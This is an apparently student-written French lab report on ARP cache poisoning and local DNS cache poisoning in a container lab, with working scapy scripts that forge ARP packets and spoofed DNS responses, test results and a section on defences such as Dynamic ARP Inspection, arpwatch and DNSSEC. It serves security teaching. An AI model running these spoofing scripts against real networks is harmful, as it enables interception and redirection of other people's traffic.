# Exercice 1 · ARP cache poisoning, puis MITM

## Task 1 : la variante A (request) à fond ; B (reply) et C (gratuitous ARP) : essayez et notez ce que vous observez

### Adresses du labo (relevées avec `ip addr`)

| Rôle            | Conteneur       | IP          | MAC                 |
|-----------------|-----------------|-------------|---------------------|
| A — victime     | `A-10.9.0.5`    | 10.9.0.5    | `3e:0c:73:b4:22:ac` |
| B — victime     | `B-10.9.0.6`    | 10.9.0.6    | `16:0f:f1:26:ae:54` |
| M — attaquant   | `M-10.9.0.105`  | 10.9.0.105  | `c2:02:35:a7:0c:96` |

**But :** empoisonner le cache de A pour que `10.9.0.6` (IP de B) pointe vers la MAC de M.
**Réussi quand :** `arp -n` sur A affiche la MAC de M en face de 10.9.0.6.

### État "avant" (cache sain)

- Sur A : `10.9.0.6 → 16:0f:f1:26:ae:54` (vraie MAC de B) ✅ capture
- Sur B : `10.9.0.5 → 3e:0c:73:b4:22:ac` (vraie MAC de A)

### Script d'attaque (sur M) — `poison.py`

```python
#!/usr/bin/env python3
import sys
from scapy.all import *

IP_A, MAC_A = "10.9.0.5", "3e:0c:73:b4:22:ac"
IP_B, MAC_B = "10.9.0.6", "16:0f:f1:26:ae:54"
IP_M, MAC_M = "10.9.0.105", "c2:02:35:a7:0c:96"

mode = sys.argv[1] if len(sys.argv) > 1 else "request"

if mode == "request":       # Variante A
    eth = Ether(dst=MAC_A, src=MAC_M)
    arp = ARP(op=1, psrc=IP_B, hwsrc=MAC_M, pdst=IP_A, hwdst=MAC_A)
elif mode == "reply":       # Variante B
    eth = Ether(dst=MAC_A, src=MAC_M)
    arp = ARP(op=2, psrc=IP_B, hwsrc=MAC_M, pdst=IP_A, hwdst=MAC_A)
elif mode == "gratuitous":  # Variante C
    eth = Ether(dst="ff:ff:ff:ff:ff:ff", src=MAC_M)
    arp = ARP(op=2, psrc=IP_B, hwsrc=MAC_M, pdst=IP_B, hwdst="ff:ff:ff:ff:ff:ff")

sendp(eth/arp)
print(f"[+] Paquet '{mode}' envoyé : 10.9.0.6 = {MAC_M}")
```

Usage (root dans M) : `python3 poison.py request` | `reply` | `gratuitous`

### Variante A — request (avant / après)

À gauche A, à droite M. Avant : `10.9.0.6 → 16:0f:f1:26:ae:54` (vrai B). Après `poison.py request` : `10.9.0.6 → c2:02:35:a7:0c:96` (M). ✅

<img width="820" alt="request avant/apres" src="https://github.com/user-attachments/assets/b32f0439-77a6-46b6-b71e-839913df01cc" />

### Protocole de test (chaque variante × 2 situations)

Pour chaque variante, tester les deux cas et noter le résultat avec `arp -n` sur A.

```bash
# CAS 1 — A ne connaît PAS B (ne pas pinguer avant !)
# sur A :
arp -d 10.9.0.6 ; arp -n         # plus d'entrée pour 10.9.0.6
# sur M :
python3 poison.py reply          # (puis gratuitous)
# sur A :
arp -n                           # l'entrée a-t-elle été créée ? (normalement NON)

# CAS 2 — A connaît déjà B
# sur A :
arp -d 10.9.0.6 ; ping -c1 10.9.0.6 ; arp -n   # vraie MAC de B présente
# sur M :
python3 poison.py reply          # (puis gratuitous)
# sur A :
arp -n                           # écrasée vers MAC_M ? (normalement OUI)
```

> ⚠️ Piège : le `ping` recrée une entrée légitime (vrai B). Pour le **Cas 1**, ne
> jamais pinguer avant l'attaque, sinon on teste en réalité le Cas 2.
> Rappel syntaxe : `arp -d` seul → `need host name` ; toujours `arp -d 10.9.0.6`.

<img width="820" alt="tests reply / gratuitous" src="https://github.com/user-attachments/assets/feaaa013-ac4f-4db3-aa11-a50ba8694a00" />
<img width="820" alt="cas 2 reply ecrase l'entree" src="https://github.com/user-attachments/assets/3bdba884-2ff1-4460-a140-09c13066c771" />
<img width="820" alt="variante gratuitous envoyee depuis M" src="https://github.com/user-attachments/assets/4b2dd131-aba4-4a71-802c-a74860de91fb" />

### Résultats observés

| Variante        | Cas 1 (pas d'entrée) | Cas 2 (entrée existante) |
|-----------------|----------------------|--------------------------|
| A — request     | ✅ entrée créée → M   | ✅ entrée écrasée → M     |
| B — reply       | ❌ ignorée            | ✅ entrée écrasée → M     |
| C — gratuitous  | ❌ ignorée            | ✅ entrée écrasée → M     |

### Explication (point d'examen)

Une **request** adressée à A pousse A à mémoriser l'expéditeur (il va devoir lui
répondre) → elle **crée** l'entrée. Une **reply** non sollicitée est traitée avec
méfiance (`arp_accept=0`) : Linux **met à jour** une entrée existante mais **n'en
crée pas** → elle ne marche que si A connaissait déjà B. D'où : la request est
l'arme fiable, la reply/gratuitous dépendent de l'état du cache.

## Défenses — « Qu'est-ce qui aurait tout rendu inutile ? » (STOP 2 : la défense)

| Axe         | Contre-mesure                                                                                 |
|-------------|-----------------------------------------------------------------------------------------------|
| **Chiffrer** | SSH, TLS : au milieu, l'attaquant ne lit plus et ne peut rien modifier sans être vu. *(cours de crypto)* |
| **Empêcher** | Sur le poste : MAC de la passerelle en **entrée ARP statique**, interdire les gratuitous ARP. Côté switch : **DAI** (Dynamic ARP Inspection) + DHCP snooping, port security, VLAN. *(cours de Samuel)* |
| **Détecter** | Une IP qui change de MAC, une rafale d'ARP non sollicités → **arpwatch**, IDS.                 |

Lien avec le cadre : chiffrer casse la *Collection/Credential Access* (l'attaquant
reste au milieu mais ne tire rien), empêcher coupe l'attaque à la racine, détecter
limite sa durée de vie.

## Classement ATT&CK & CIA
- **T1557.002** ARP Cache Poisoning · **T1040** Network Sniffing
- Tactiques : Credential Access, Collection
- Pilier CIA menacé : **Confidentialité** (on se met en position d'écouter) → brique du MITM (Task 2).

# Exercice 2 · DNS Cache Poisoning (Local DNS Attack Lab)

## Environnement

| Rôle                     | Conteneur / IP     |
|--------------------------|--------------------|
| User (victime)           | `user` — 10.9.0.5  |
| Local DNS Server (BIND9) | `local-dns-server` — 10.9.0.53 |
| Attacker Nameserver      | `attacker-ns` — 10.9.0.153 (zone `attacker32.com` + fausse zone `example.com`) |
| Attacker                 | `seed-attacker` — 10.9.0.1 |

Simplifications volontaires du labo (dans `named.conf.options`) :
- Port source DNS **fixé à 33333** (normalement aléatoire → rendrait l'attaque bien plus dure).
- **DNSSEC désactivé** (sinon les réponses forgées seraient rejetées).

## 2.4 — Test du setup (état "avant")

**a) `dig ns.attacker32.com`** → `10.9.0.153`
Le DNS local (10.9.0.53) a une *forward zone* pour `attacker32.com` : il transmet
la requête au nameserver de l'attaquant, qui répond depuis son fichier de zone. ✅ Setup correct.

**b) `dig www.example.com`** (via DNS local) → `connection timed out`
Le DNS local tente de résoudre via les vrais serveurs `example.com` sur Internet
mais n'y parvient pas (accès Internet de la VM requis). Chemin légitime = pas de réponse.

**c) `dig @ns.attacker32.com www.example.com`** → `1.2.3.5`
En interrogeant directement le nameserver de l'attaquant, on obtient la **fausse IP**
`1.2.3.5` (fausse zone `example.com` hébergée sur 10.9.0.153).

> Objectif de la Task 2 : faire en sorte que la commande (b), **sans `@`**, renvoie
> elle aussi `1.2.3.5` — sans que l'utilisateur n'interroge jamais l'attaquant.

## Task 2 — Cache poisoning du DNS local

### Principe
Plutôt que de spoofer la réponse vers l'utilisateur à chaque requête, on empoisonne
le **cache du serveur DNS local** : une seule réponse forgée suffit, et l'effet dure
jusqu'à expiration du TTL (259200 s ≈ 3 jours). Toute victime utilisant ce DNS local
sera trompée, sans action supplémentaire de l'attaquant.

### Préparatifs
- Interface du réseau 10.9.0.0/24 : `br-________` (relevée via `ip -br addr | grep 10.9.0`)
- Nom spoofé : `www.example.com` (cohérent entre filtre de sniff, dig et zone)
- Cache vidé avant chaque essai : `rndc flush` sur le DNS local
- Internet fonctionnel (NAT du routeur réparé, cf. section précédente)

### Code — `dns_attack.py`
```python
#!/usr/bin/env python3
from scapy.all import *

IFACE = "br-xxxxxxxxxxxx"      # interface du réseau 10.9.0.0/24
NAME  = "www.example.com"

def spoof_dns(pkt):
    if (DNS in pkt and NAME in pkt[DNS].qd.qname.decode('utf-8')):
        IPpkt  = IP(dst=pkt[IP].src, src=pkt[IP].dst)      # on se fait passer pour le serveur légitime
        UDPpkt = UDP(dport=pkt[UDP].sport, sport=53)

        Anssec = DNSRR(rrname=pkt[DNS].qd.qname, type='A',   # Answer (Task 2)
                       ttl=259200, rdata='1.2.3.5')
        NSsec  = DNSRR(rrname='example.com', type='NS',      # Authority (Task 3)
                       ttl=259200, rdata='ns.attacker32.com')
        Addsec = DNSRR(rrname='ns.attacker32.com', type='A', # Additional (Task 5)
                       ttl=259200, rdata='10.9.0.153')

        DNSpkt = DNS(id=pkt[DNS].id, qd=pkt[DNS].qd, aa=1, rd=0, qr=1,
                     qdcount=1, ancount=1, nscount=1, arcount=1,
                     an=Anssec, ns=NSsec, ar=Addsec)
        send(IPpkt/UDPpkt/DNSpkt, verbose=0)
        print(f"[+] Réponse forgée envoyée pour {NAME}")

sniff(iface=IFACE, filter='udp and dst port 53', prn=spoof_dns)
```

### Déroulé
1. (DNS local) `rndc flush`
2. (Attaquant) `python3 /volumes/dns_attack.py` — laisser tourner
3. (User) `dig www.example.com`
4. (DNS local) `rndc dumpdb -cache` puis inspecter le cache

### Observations
- **`dig www.example.com` (sans `@`) renvoie `1.2.3.5`** — le DNS local sert la fausse
  réponse depuis son cache, alors que l'utilisateur n'a jamais interrogé l'attaquant.
- **Cache empoisonné** — le dump du cache contient :
  - `www.example.com. 259200 IN A 1.2.3.5` (section Answer)
  - `example.com. 259200 IN NS ns.attacker32.com.` (section Authority, Task 3) → **tout
    le domaine** `example.com` est désormais résolu par le serveur de l'attaquant, pas
    seulement `www`. C'est la réponse à « pour quels noms ? ».
- **Task 5 (section Additional)** — l'entrée `ns.attacker32.com A 10.9.0.153` est
  **hors de la zone `example.com`** (elle appartient à `attacker32.com`). BIND applique
  une règle de *bailiwick* : il n'accepte en cache que les enregistrements relevant de
  l'autorité du serveur qui répond. Une entrée hors-zone (et a fortiori une entrée
  sans rapport comme `www.facebook.com`) est **rejetée**. C'est le point intéressant :
  on ne peut pas injecter n'importe quoi, seulement ce qui est « dans le périmètre ».

### Questions du débrief
- **Combien de temps la victime reste-t-elle trompée ?** → jusqu'à expiration du TTL
  (259200 s ≈ 3 jours) ou un `rndc flush`. L'attaquant n'a eu à spoofer qu'une fois.
- **Pour quels noms ?** → grâce au faux NS (Task 3), **tous** les noms de `example.com`
  (`www`, `mail`, etc.), pas uniquement celui attaqué.

### Pourquoi ça marche (confiance trompée)
Le DNS local fait confiance à la **première** réponse plausible (bon ID de transaction,
bon port). Le labo facilite l'attaque en fixant le port source à 33333 et en désactivant
DNSSEC. Sans ces simplifications (port aléatoire + signatures DNSSEC), la réponse forgée
serait rejetée.

## ATT&CK & CIA
- **T1557** Adversary-in-the-Middle · Tactiques : Credential Access, Collection
- Pilier CIA : **Intégrité** (on falsifie la résolution de noms) → redirige la victime.
<img width="1512" height="447" alt="image" src="https://github.com/user-attachments/assets/3288976d-477e-462f-a8be-4cbc20d772c1" />
